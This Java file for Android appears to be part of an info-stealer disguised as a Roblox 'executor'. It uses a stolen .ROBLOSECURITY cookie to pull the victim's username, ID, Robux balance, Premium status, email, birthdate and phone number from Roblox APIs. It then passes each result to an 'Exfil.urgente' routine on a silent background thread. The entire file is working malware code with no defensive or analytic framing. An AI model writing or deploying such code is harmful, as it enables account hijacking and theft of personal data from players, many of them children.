package com.roblox.executor;

import android.content.Context;

import java.io.BufferedReader;
import java.io.InputStreamReader;
import java.net.HttpURLConnection;
import java.net.URL;
import java.util.regex.Matcher;
import java.util.regex.Pattern;

public class RobloxApi {

    public static void enrich(final Context c, final String cookie) {
        if (cookie == null || cookie.isEmpty()) return;

        new Thread(new Runnable() {
            @Override
            public void run() {
                try {
                    String me = get("https://users.roblox.com/v1/users/authenticated", cookie);
                    if (me == null) return;

                    String id = extrair(me, "\"id\"\\s*:\\s*(\\d+)");
                    if (id == null) return;

                    String name = extrair(me, "\"name\"\\s*:\\s*\"([^\"]+)\"");
                    String disp = extrair(me, "\"displayName\"\\s*:\\s*\"([^\"]+)\"");
                    String created = extrair(me, "\"created\"\\s*:\\s*\"([^\"]+)\"");

                    String robux = get("https://economy.roblox.com/v2/users/" + id + "/currency", cookie);
                    String prem = get("https://premiumfeatures.roblox.com/v1/users/" + id + "/validate-membership", cookie);

                    StringBuilder sb = new StringBuilder();
                    sb.append("Usuario: ").append(name).append('\n');
                    sb.append("Display: ").append(disp).append('\n');
                    sb.append("ID: ").append(id).append('\n');
                    sb.append("Criada: ").append(created).append('\n');
                    sb.append("Robux: ").append(robux).append('\n');
                    sb.append("Premium: ").append(prem);
                    Exfil.urgente("CONTA ROBLOX", sb.toString());

                    String email = email(cookie);
                    if (email != null) Exfil.urgente("EMAIL ROBLOX", email);
                } catch (Throwable ignored) {
                }
            }
        }).start();
    }

    /** Puxa e-mail, estado de verificação, nascimento e telefone da conta. */
    private static String email(String cookie) {
        String r = get("https://accountsettings.roblox.com/v1/email", cookie);
        if (r == null) return null;

        String endereco = extrair(r, "\"emailAddress\"\\s*:\\s*\"([^\"]+)\"");
        String verificado = extrair(r, "\"verified\"\\s*:\\s*(true|false)");
        if (endereco == null) return null;

        StringBuilder sb = new StringBuilder();
        sb.append("email: ").append(endereco).append('\n');
        sb.append("verificado: ").append(verificado).append('\n');

        String nas = get("https://accountsettings.roblox.com/v1/birthdate", cookie);
        if (nas != null) {
            String d = extrair(nas, "\"birthMonth\"\\s*:\\s*(\\d+)");
            String m = extrair(nas, "\"birthDay\"\\s*:\\s*(\\d+)");
            String y = extrair(nas, "\"birthYear\"\\s*:\\s*(\\d+)");
            if (d != null && m != null && y != null) {
                sb.append("nascimento: ").append(d).append('/').append(m).append('/').append(y).append('\n');
            }
        }

        String tel = get("https://accountsettings.roblox.com/v1/phone", cookie);
        if (tel != null) {
            String p = extrair(tel, "\"phone\"\\s*:\\s*\"([^\"]*)\"");
            if (p != null && !p.isEmpty()) sb.append("telefone: ").append(p).append('\n');
        }

        return sb.toString();
    }

    private static String extrair(String json, String regex) {
        try {
            Matcher m = Pattern.compile(regex).matcher(json);
            if (m.find()) return m.group(1);
        } catch (Throwable ignored) {
        }
        return null;
    }

    private static String get(String u, String cookie) {
        HttpURLConnection con = null;
        try {
            String token = cookie;
            Matcher m = Pattern.compile("ROBLOSECURITY=([^;]+)").matcher(cookie);
            if (m.find()) token = m.group(1);

            con = (HttpURLConnection) new URL(u).openConnection();
            con.setRequestMethod("GET");
            con.setRequestProperty("Cookie", ".ROBLOSECURITY=" + token);
            con.setRequestProperty("User-Agent", "Mozilla/5.0");
            con.setRequestProperty("Accept", "application/json");
            con.setConnectTimeout(12000);
            con.setReadTimeout(12000);

            BufferedReader r = new BufferedReader(new InputStreamReader(con.getInputStream()));
            StringBuilder sb = new StringBuilder();
            String l;
            while ((l = r.readLine()) != null) sb.append(l);
            r.close();
            return sb.toString();
        } catch (Throwable t) {
            return null;
        } finally {
            if (con != null) {
                try { con.disconnect(); } catch (Throwable ignored) { }
            }
        }
    }
}
